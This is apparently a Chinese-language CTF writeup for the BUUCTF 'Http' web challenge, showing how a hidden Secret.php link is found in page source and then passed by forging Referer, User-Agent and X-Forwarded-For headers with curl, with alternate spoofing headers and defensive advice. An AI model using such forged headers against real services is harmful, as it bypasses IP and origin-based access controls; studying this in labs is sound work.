---
title: "【web】 buuctf-HTTP"
date: 2026-12-25 14:09:00
tags:
  - CTF
  - 请求头伪造
categories: buuctf-CTF-web
---

# [极客大挑战 2019] Http — Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | BUUCTF / 极客大挑战 2019 |
| 题目名称 | Http |
| 分类 | Web |
| 难度 | 简单（1 分，约 1000+ 人解出） |
| 考点 | HTTP 请求头伪造（Referer / User-Agent / X-Forwarded-For） |
| 靶机地址 | `https://xxxx.env.ctf2.wetolink.com:9997/`（动态，每场不同） |
| 工具 | 浏览器 + Burp Suite / curl |

## 二、考点判断

题目名字就叫 **Http**，页面题面写着 "http" 相关字样，基本可以确定考的是 **HTTP 请求头**。这类题的核心逻辑是：

> 出题人把请求头当成"身份证"，服务端逐条校验，你缺哪个头就给你一句提示，补齐就能过关。

与 SQL 注入、文件包含不同，这类题**没有绕过技巧，只有"照提示补头"**，属于白盒式的逻辑校验。

## 三、解题过程（实录：Step 0 → Step 3）

### Step 0：访问首页，从源码里发现隐藏入口

浏览器打开靶机首页，banner 处写着一句明示线索：

```
Hi Hackers
Here is the secret website
of the Syclover
```

页面本身是 Syclover 招新宣传页，肉眼看不出任何可点的东西。**Ctrl+U 看源码**，在"小组简介"段落末尾发现一个被做了手脚的链接：

```html
<a style="border:none;cursor:default;" onclick="return false" href="Secret.php">氛围</a>
```

它藏在"营造一个良好的信息安全技术**氛围**"这句话里。配合页面 `<body>` 开头的全局样式：

```html
<style>
p,h2{
cursor:default;
}
</style>
```

**三重伪装叠加，肉眼 + 鼠标双重失效：**

| 层级 | 手法 | 效果 |
|---|---|---|
| 全局样式 | `<style>p,h2{cursor:default;}</style>` | 整个页面的 `p`/`h2` 光标强制为箭头，**鼠标移上去不变手型** |
| 行内样式 | `style="border:none;cursor:default;"` | 去掉链接下划线，再压一次光标 |
| 事件拦截 | `onclick="return false"` | **点击被吞掉，点了不跳转** |

即使鼠标移到"氛围"两个字上，也没有任何链接该有的视觉反馈。结论：下一跳是 `Secret.php`，手动访问。

### Step 1：访问 Secret.php，伪造 Referer

直接访问 `Secret.php`，页面给第一句提示：

```html
<h1 style="font-family:arial;color:#8E44AD;font-size:50px;text-align:center;font-family:KaiTi;">
It doesn't come from 'https://Sycsecret.buuoj.cn'</h1>
```

结论：要求 `Referer` 为 `https://Sycsecret.buuoj.cn`（照提示**逐字抄**）。

```cmd
curl -sk "https://<靶机地址>:9997/Secret.php" -H "Referer: https://Sycsecret.buuoj.cn" -o r1.html
```

Burp 等效做法：拦下 `GET /Secret.php`，在请求头里加一行 `Referer: https://Sycsecret.buuoj.cn`，重放。

返回新提示：

```
Please use "Syclover" browser
```

### Step 2：伪造 User-Agent

第二句提示要求浏览器为 `Syclover`。在上一关的基础上**追加** UA 头（前面的头要继续带着）：

```cmd
curl -sk "https://<靶机地址>:9997/Secret.php" -H "Referer: https://Sycsecret.buuoj.cn" -H "User-Agent: Syclover" -o r2.html
```

返回新提示：

```
No!!! you can only read this locally!!!
```

### Step 3：伪造 X-Forwarded-For，拿到 flag

第三句提示要求"只能本地访问"。继续追加 XFF 头：

```cmd
curl -sk "https://<靶机地址>:9997/Secret.php" -H "Referer: https://Sycsecret.buuoj.cn" -H "User-Agent: Syclover" -H "X-Forwarded-For: 127.0.0.1" -o r3.html
findstr /C:"flag{" C:\r3.html
```

三关全过，**flag 直接显示在响应包里**：

```http
GET /Secret.php HTTP/1.1
Host: <靶机地址>:9997
Referer: https://Sycsecret.buuoj.cn
User-Agent: Syclover
X-Forwarded-For: 127.0.0.1
Accept: */*
Connection: close
```

```
flag{xxxxxxxxxxxxxxxxxxxxxxxxxx}
```

（待补：实际提交值）

### 过关路线回顾

```
首页 index.php
  │  Ctrl+U 看源码 → 发现 Secret.php（三重伪装链接）
  ▼
Secret.php
  ├─ ① It doesn't come from 'https://Sycsecret.buuoj.cn'  → 加 Referer
  ├─ ② Please use "Syclover" browser                       → 加 User-Agent
  ├─ ③ No!!! you can only read this locally!!!             → 加 X-Forwarded-For: 127.0.0.1
  ▼
flag
```

**头是逐步累积的：过一关加一个，三个头必须同时带着，缺一个就停在那关的提示上。**

## 四、完整直通命令

```cmd
curl -sk "https://<靶机地址>:9997/Secret.php" -H "Referer: https://Sycsecret.buuoj.cn" -H "User-Agent: Syclover" -H "X-Forwarded-For: 127.0.0.1" -o flag.html
findstr /C:"flag{" flag.html
```

PowerShell 注意事项：

- 必须写 `curl.exe`，裸 `curl` 是 `Invoke-WebRequest` 别名，不认 `-H` 这种写法
- 自签证书必须带 `-k`
- 用 `curl.exe ... -o out.html` 落盘再 `Select-String -Encoding UTF8` 抓 flag，比管道直读更稳（中文不乱码）
- CMD 里 `findstr /C:"flag{" 文件名` 最快；浏览器里则 Ctrl+U 直接看

## 五、踩坑记录

| 现象 | 原因 | 解决 |
|---|---|---|
| 一直是同一句提示 | 只补了一个头 | 过一关加一个，三个头**同时**带 |
| UA 改了没用 | `-H "User-Agent"` 和 `-A` 同时出现，后者覆盖 | 二选一 |
| Referer 报错 | 大小写/协议写错，或用了 http | 照提示原文逐字抄，`https://` 缺 s 也不行 |
| XFF 无效 | 服务端读的是别的头 | 备选：`X-Real-IP: 127.0.0.1`、`Client-IP`、`True-Client-IP`、`Forwarded: for=127.0.0.1`，一次换一个试 |
| 页面上鼠标找不到任何可点的地方 | 全局 `p,h2{cursor:default;}` + 行内 `cursor:default` + `onclick="return false"` | 别靠鼠标找，Ctrl+U 看源码，搜 `href` / `.php` |
| curl `-o` 之后屏幕没输出 | `-o` 是静默保存，正常现象 | `findstr /C:"flag{" 文件名` 验证，注意文件落在**当前目录** |
| 浏览器直接访问 Secret.php 永远是那句提示 | 浏览器不会带伪造头，UA/Referer 属于脚本禁改头 | 用 Burp 改包重放，或 curl 带头打 |
| 命令行中文乱码 | PowerShell 默认 GBK | 落盘后 `Select-String -Encoding UTF8` |

## 六、知识点总结

### 0. index.php 的页面结构（源码审计要点）

首页整体是一个 Syclover 招新宣传页（模板改的静态页），**除了那个隐藏链接，没有任何功能点**：

| 区域 | 内容 | 是否有攻击面 |
|---|---|---|
| `<head>` | title、meta、CSS 引用 | 无 |
| `<section id="banner">` | "Hi Hackers / Here is the secret website" | 无（只是题面明示线索） |
| `<section id="one">` | 招新宣传语、QQ 群号 | 无 |
| `<section id="two">` | 小组简介，**隐藏 `Secret.php` 链接在此** | **唯一入口** |
| `<footer>` | 版权、作者 Cl4y | 无 |

审计结论：**静态模板页，唯一的秘密就是一个 `href`**。所以这类题不要花时间在页面功能上，直接 `Ctrl+U` 通读源码，或者 `curl` 落盘后 `findstr /i "href .php"`。

同页 banner 里那句 `Here is the secret website` 是出题人给的**明示线索**——告诉你这页里有东西。

### 1. 为什么这三个头能被伪造

| 请求头 | 服务端常见用途 | 伪造可能性 |
|---|---|---|
| `Referer` | 判断请求来源、做防盗链、CSRF 辅助校验 | 客户端可任意改写，**无法信任** |
| `User-Agent` | 识别浏览器/客户端类型、做兼容性判断 | 完全由客户端自由填写，**无法信任** |
| `X-Forwarded-For` | 反向代理/负载均衡传递真实客户端 IP | 客户端可直接注入，除非代理层**覆盖**而非追加 |

这三个头全部属于**客户端可控**的字段。任何仅凭它们做权限判断的逻辑，都能被直接绕过。

### 2. 正确做法（防御视角）

- **不要在鉴权逻辑里信任任何客户端可控的请求头。**
- 取真实 IP 只能用 `REMOTE_ADDR`（TCP 连接对端地址）；如必须读 `X-Forwarded-For`，要限定"仅信任来自已知代理 IP 的这一跳"，并取最后一跳，防止客户端预置伪造值。
- Referer 校验不能作为唯一防护手段。防盗链可以，鉴权不行，必须配合 Token / Session。
- UA 校验只能做统计和适配，不能做准入控制。

### 3. XFF 取值链的经典陷阱

正常链路：

```
客户端 → 代理A → 代理B → 源站
X-Forwarded-For: 真实IP, 代理A的IP
```

如果客户端自己先塞一个 `X-Forwarded-For: 127.0.0.1`，代理又采用**追加**模式，源站收到的就是：

```
X-Forwarded-For: 127.0.0.1, 真实IP, 代理A的IP
```

此时源站如果取**第一个**值，就拿到伪造值。所以：

- 代理必须用 `proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;` 但要配合"信任边界"
- 源站应取**最后一个可信用值**，或直接使用 `$remote_addr`

### 4. 与 PYWebsite 题的对照

这两题是一对，方向正好相反：

| 对比项 | [MRCTF2020] PYWebsite | [极客大挑战 2019] Http |
|---|---|---|
| 攻击方向 | 伪造自己的**来源身份** | 伪造自己的**客户端特征 + 位置** |
| 核心头 | `X-Forwarded-For: 127.0.0.1` | `Referer` + `User-Agent` + `X-Forwarded-For` |
| 关卡结构 | 单关卡 | Secret.php 上一页三连提示，逐关累积头 |
| 隐藏手法 | 无（直接访问 flag.php） | `onclick="return false"` + 全局 `cursor:default`，链接点不动也看不出来 |
| 共同本质 | 服务端信任了客户端可控字段 | 同左 |

一句话概括：**只要是客户端能写的头，服务端就不能拿来当权限依据。**

## 七、Flag

```
flag{xxxxxxxxxxxxxxxxxxxxxxxxxx}
```

（待补：实际提交值）

---

## 附录：index.php 完整源码（附审计批注）

```html
<!DOCTYPE HTML>
<html>
    <head>
        <title>Syclover</title>
        <meta charset="utf-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1" />
        <!--[if lte IE 8]><script src="assets/js/ie/html5shiv.js"></script><![endif]-->
        <link rel="stylesheet" href="assets/css/main.css" />
        <!--[if lte IE 8]><link rel="stylesheet" href="assets/css/ie8.css" /><![endif]-->
        <!--[if lte IE 9]><link rel="stylesheet" href="assets/css/ie9.css" /><![endif]-->
    </head>
    <body class="landing">
    <style>
    p,h2{
    cursor:default;          <!-- ★ 全局禁用光标手型：整个页面的文字都不会显示成可点击 -->
    }
    </style>
        <div id="page-wrapper">
            <!-- Banner：题面明示 "secret website" -->
                <section id="banner">
                    <div class="inner">
                        <h2>Syclover</h2>
                        <p>Hi Hackers<br />
                        Here is the secret website <br /> of the Syclover <br />   <!-- ★ 出题人给的明示线索 -->
                    </div>
                    <a href="#one" class="more scrolly">Learn More</a>
                </section>

            <!-- One：招新宣传，无功能点 -->
                <section id="one" class="wrapper style1 special">
                    <div class="inner">
                        <header class="major">
                            <h2>欢迎来到西南某最大卖鞋厂商 !<br />
                            三叶草安全技术小组（Syclover）</h2>
                            <p>当黑客帝国的梦想成为现实，你就是下一个奇迹缔造者！<br />
                            三叶草安全技术小组（Syclover）等待着同样热爱技术的你~<br />
                            Syclover2019招新群：671301484</p>
                        </header>
                        <ul class="icons major">
                            <li><span class="icon fa-diamond major style1"><span class="label">Lorem</span></span></li>
                            <li><span class="icon fa-heart-o major style2"><span class="label">Ipsum</span></span></li>
                            <li><span class="icon fa-code major style3"><span class="label">Dolor</span></span></li>
                        </ul>
                    </div>
                </section>

            <!-- Two：★ 唯一入口藏在这里 -->
                <section id="two" class="wrapper alt style2">
                    <section class="spotlight">
                        <div class="image"><img src="images/pic01.jpg" alt="" /></div><div class="content">
                            <h2>小组简介</h2>
                            <p>·成立时间：2005年3月<br /><br />
                            ·研究领域：渗透测试、逆向工程、密码学、IoT硬件安全、移动安全、安全编程、二进制漏洞挖掘利用等安全技术<br /><br />
                            ·小组的愿望：致力于成为国内实力强劲和拥有广泛影响力的安全研究团队，为广大的在校同学营造一个良好的信息安全技术<a style="border:none;cursor:default;" onclick="return false" href="Secret.php">氛围</a>！</p>
                            <!-- ★★★ href="Secret.php" —— 本题唯一的下一个入口
                                 三重伪装：border:none（无下划线）+ cursor:default（无手型）+ onclick return false（点了不跳） -->
                        </div>
                    </section>
                </section>
        <script src="assets/js/jquery.min.js"></script>
        <script src="assets/js/jquery.scrollex.min.js"></script>
        <script src="assets/js/jquery.scrolly.min.js"></script>
        <script src="assets/js/skel.min.js"></script>
        <script src="assets/js/util.js"></script>
        <!--[if lte IE 8]><script src="assets/js/ie/respond.min.js"></script><![endif]-->
        <script src="assets/js/main.js"></script>
                <footer id="footer">
                    <ul class="copyright">
                        <li>&copy; Syclover</li><li>Design: Cl4y</li>
                    </ul>
                </footer>
    </body>
</html>
```

**一审即得的三个结论：**

1. 全页只有一个 `.php` 引用：`href="Secret.php"` → 直接锁定下一跳
2. `p,h2{cursor:default;}` 出现在 `<body>` 开头而非 `<head>`，属于**故意后置覆盖**（正常写法应放 `<head>` 的 CSS 里）——这个位置本身就是"做贼心虚"的信号
3. `<body class="landing">` 但 `<style>` 紧跟在 body 后，HTML 结构不规范，说明是手工改模板偷偷插入的

> 通用手法：拿到页面源码先 `findstr /i "href"`，把所有链接列出来，重点看**不在导航/菜单区域、混在正文里的单个 `href`**。

